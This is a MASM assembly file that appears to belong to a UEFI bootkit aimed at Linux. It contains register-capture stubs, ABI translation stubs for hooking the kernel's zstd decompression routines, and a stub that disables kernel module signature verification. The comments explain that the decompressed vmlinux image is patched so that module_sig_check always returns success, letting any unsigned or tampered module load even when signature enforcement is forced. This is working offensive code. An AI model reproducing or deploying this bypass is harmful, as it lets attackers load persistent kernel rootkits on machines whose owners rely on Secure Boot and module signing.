; --------------------------------------------------------------------------------------------------------------------------------------------
; --------------------------------------------------------------------------------------------------------------------------------------------



;    MASM stubs for SysV ABI register capture, ABI translation, and vmlinux hooks.
;
;    This file contains three categories of assembly routines:
;
;                        1. SysV register readers (Boot_HooksAsm_AsmReadRdi/Rsi/Rdx/Rcx/R8/R9)
;                           Single-instruction stubs that capture a SysV ABI argument register into rax so it can be read from C code before any C statement has a chance to clobber the register. These MUST be called as the very first statements in any hook function that intercepts a SysV ABI call.
;
;                        2. SysV call stubs (Boot_HooksAsm_CallSysV_*)
;                           Translation stubs that receive arguments in Microsoft x64 ABI registers (rcx/rdx/r8/r9/stack) and re-issue the call with the correct SysV AMD64 ABI register layout (rdi/rsi/rdx/rcx/r8/r9/stack) before jumping to the original function. A tail-call jmp is used instead of call to avoid introducing an extra stack frame, the original function returns directly to our caller.
;
;                        3. vmlinux hook stubs (Boot_HooksAsm_HooksLinuxKernel_Vmlinux_*)
;                           Pure ASM hooks installed directly onto the decompressed vmlinux image. These do not use the faux-call trampoline mechanism, they are either referenced by address for potential future use, or their logic is replicated as an inline patch applied directly to the target function.



.code



; --------------------------------------------------------------------------------------------------------------------------------------------
; SysV REGISTER READERS
;
; vmlinuz is a Linux ELF binary and follows the SysV AMD64 ABI. When our UEFI hook function is entered, the CPU registers still hold the original SysV arguments passed by the Linux caller. However, the EDK2/MSVC compiler assumes Microsoft x64 ABI and will immediately start using those registers for its own purposes as soon as any C statement executes.
;
; These stubs must therefore be called BEFORE any other C code in the hook body. Each stub moves one SysV argument register into rax (the return value register, which is safe to overwrite) and returns it to the C caller.
; --------------------------------------------------------------------------------------------------------------------------------------------



; rdi, SysV arg1
Boot_HooksAsm_AsmReadRdi PROC
	mov     rax, rdi        ; capture rdi (arg1) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadRdi ENDP



; rsi, SysV arg2
Boot_HooksAsm_AsmReadRsi PROC
	mov     rax, rsi        ; capture rsi (arg2) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadRsi ENDP



; rdx, SysV arg3
Boot_HooksAsm_AsmReadRdx PROC
	mov     rax, rdx        ; capture rdx (arg3) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadRdx ENDP



; rcx, SysV arg4
Boot_HooksAsm_AsmReadRcx PROC
	mov     rax, rcx        ; capture rcx (arg4) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadRcx ENDP



; r8, SysV arg5
Boot_HooksAsm_AsmReadR8 PROC
	mov     rax, r8         ; capture r8 (arg5) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadR8 ENDP



; r9, SysV arg6
Boot_HooksAsm_AsmReadR9 PROC
	mov     rax, r9         ; capture r9 (arg6) into return register before C clobbers it
	ret
Boot_HooksAsm_AsmReadR9 ENDP



; --------------------------------------------------------------------------------------------------------------------------------------------
; SysV CALL STUB - zstd_decompress_dctx (5 arguments)
;
; zstd_decompress_dctx(ZSTD_DCtx *dctx, void *dst, size_t dstCapacity, const void *src, size_t srcSize)
;
; The C hook (Boot_HooksLinuxKernel_Vmlinuz_ZstdDecompressDctx) receives its arguments in Microsoft x64 ABI layout and needs to forward them to the original Linux function in SysV layout. A direct C call would corrupt the argument registers, this stub performs the translation manually.
;
; Microsoft x64 ABI (how the C compiler passes args to this stub):
;   rcx        = dctx           (arg1)
;   rdx        = dst            (arg2)
;   r8         = dstCapacity    (arg3)
;   r9         = src            (arg4)
;   [rsp+28h]  = srcSize        (arg5)  - past home space (4 * 8) + return address (8) = 28h
;
; SysV AMD64 ABI (how the original function expects them):
;   rdi        = dctx           (arg1)
;   rsi        = dst            (arg2)
;   rdx        = dstCapacity    (arg3)
;   rcx        = src            (arg4)
;   r8         = srcSize        (arg5)
;
; We use jmp instead of call so the original function returns directly to our caller, keeping the stack balanced without introducing an extra frame.
; --------------------------------------------------------------------------------------------------------------------------------------------

EXTERN Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx:QWORD

Boot_HooksAsm_CallSysV_Vmlinuz_ZstdDecompressDctx PROC

	; Read arg5 from the stack FIRST, before any register is touched
	; At this point rsp points to the return address, so arg5 lives at rsp+28h (4 home space slots * 8 bytes each = 20h, plus return address = 28h)
	mov     rax, [rsp+28h]      ; srcSize - 5th argument, read before we clobber anything

	; Translate Microsoft x64 -> SysV register layout
	mov     rdi, rcx            ; arg1: dctx
	mov     rsi, rdx            ; arg2: dst
	mov     rdx, r8             ; arg3: dstCapacity  (rdx overwritten last to avoid collision)
	mov     rcx, r9             ; arg4: src
	mov     r8,  rax            ; arg5: srcSize

	; Tail-call the original - jmp preserves our caller's return address on the stack
	mov     rax, [Global_UtilsHooks_OriginalPointer_Vmlinuz_ZstdDecompressDctx]
	jmp     rax

Boot_HooksAsm_CallSysV_Vmlinuz_ZstdDecompressDctx ENDP



; --------------------------------------------------------------------------------------------------------------------------------------------
; SysV CALL STUB - __unzstd (7 arguments)
;
; __unzstd(u8 *in, s64 inLen, fill_fn, flush_fn, u64 out, usize *outLen, err_fn)
;
; Same ABI translation as above but for a 7-argument function. Arguments 1-6 map to registers in both ABIs (though in different registers), and argument 7 is on the stack in both ABIs but at different offsets. The stub must insert arg7 into the correct SysV stack slot before the tail-call, using a pop/push/push sequence to place it between the return address and the top of the stack without disturbing the caller's frame.
;
; Microsoft x64 ABI (how the C compiler passes args to this stub):
;   rcx        = InputBuffer    (arg1)
;   rdx        = InputLength    (arg2)
;   r8         = Fill           (arg3)
;   r9         = Flush          (arg4)
;   [rsp+28h]  = OutputBuffer   (arg5)
;   [rsp+30h]  = OutputLength   (arg6)
;   [rsp+38h]  = ErrorCallback  (arg7)
;
; SysV AMD64 ABI (how the original function expects them):
;   rdi        = InputBuffer    (arg1)
;   rsi        = InputLength    (arg2)
;   rdx        = Fill           (arg3)
;   rcx        = Flush          (arg4)
;   r8         = OutputBuffer   (arg5)
;   r9         = OutputLength   (arg6)
;   [rsp+8]    = ErrorCallback  (arg7)  - callee sees it here because [rsp+0] = return address
; --------------------------------------------------------------------------------------------------------------------------------------------

EXTERN Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd:QWORD

Boot_HooksAsm_CallSysV_Vmlinuz_Unzstd PROC

	; Read all three stack arguments FIRST, before any register is touched
	mov     rax, [rsp+28h]      ; OutputBuffer   (arg5)
	mov     r10, [rsp+30h]      ; OutputLength   (arg6)
	mov     r11, [rsp+38h]      ; ErrorCallback  (arg7)

	; Translate Microsoft x64 -> SysV register layout for args 1-6
	mov     rdi, rcx            ; arg1: InputBuffer
	mov     rsi, rdx            ; arg2: InputLength
	mov     rdx, r8             ; arg3: Fill
	mov     rcx, r9             ; arg4: Flush
	mov     r8,  rax            ; arg5: OutputBuffer
	mov     r9,  r10            ; arg6: OutputLength

	; Insert arg7 into the correct SysV stack slot for the tail-call.
	; The callee expects [rsp+8] = arg7 (because [rsp+0] = return address after the jmp lands).
	; We achieve this by popping the return address, pushing arg7, then pushing the return address back, giving the stack layout the callee expects without adding an extra frame.
	pop     rax                 ; pop return address into rax (rsp now points past it)
	push    r11                 ; push arg7 = ErrorCallback
	push    rax                 ; push return address back on top

	; Tail-call the original
	mov     rax, [Global_UtilsHooks_OriginalPointer_Vmlinuz_Unzstd]
	jmp     rax

Boot_HooksAsm_CallSysV_Vmlinuz_Unzstd ENDP



; --------------------------------------------------------------------------------------------------------------------------------------------
; VMLINUX HOOK - module_sig_check
;
; This stub is the ASM implementation of the module_sig_check bypass. It is called by the kernel module loader with SysV ABI:
;
;   rdi = info  (struct load_info* - describes the LKM being loaded)
;   rsi = flags (module loading flags - MODULE_INIT_IGNORE_VERMAGIC etc.)
;
; The function is expected to return 0 on success (valid signature) or a negative errno on failure. By returning 0 unconditionally we make the kernel loader accept any LKM regardless of whether it is signed, unsigned, or carries an invalid signature, even with CONFIG_MODULE_SIG_FORCE enabled.
;
; NOTE: This stub is NOT installed via the faux-call trampoline mechanism. Its logic is instead replicated as a direct inline patch (xor eax,eax; ret) written onto the decompressed vmlinux image by Boot_HooksLinuxKernel_Vmlinuz_ZstdDecompressDctx. The stub is declared here to make its address available to the C linker for potential future use.
; --------------------------------------------------------------------------------------------------------------------------------------------

Boot_HooksAsm_HooksLinuxKernel_Vmlinux_ModuleSigCheck PROC

	xor     eax, eax    ; rax = 0 - return value: signature check passed (no error)
	ret                 ; return to caller - all signature verification logic skipped

Boot_HooksAsm_HooksLinuxKernel_Vmlinux_ModuleSigCheck ENDP



END



; --------------------------------------------------------------------------------------------------------------------------------------------
; --------------------------------------------------------------------------------------------------------------------------------------------
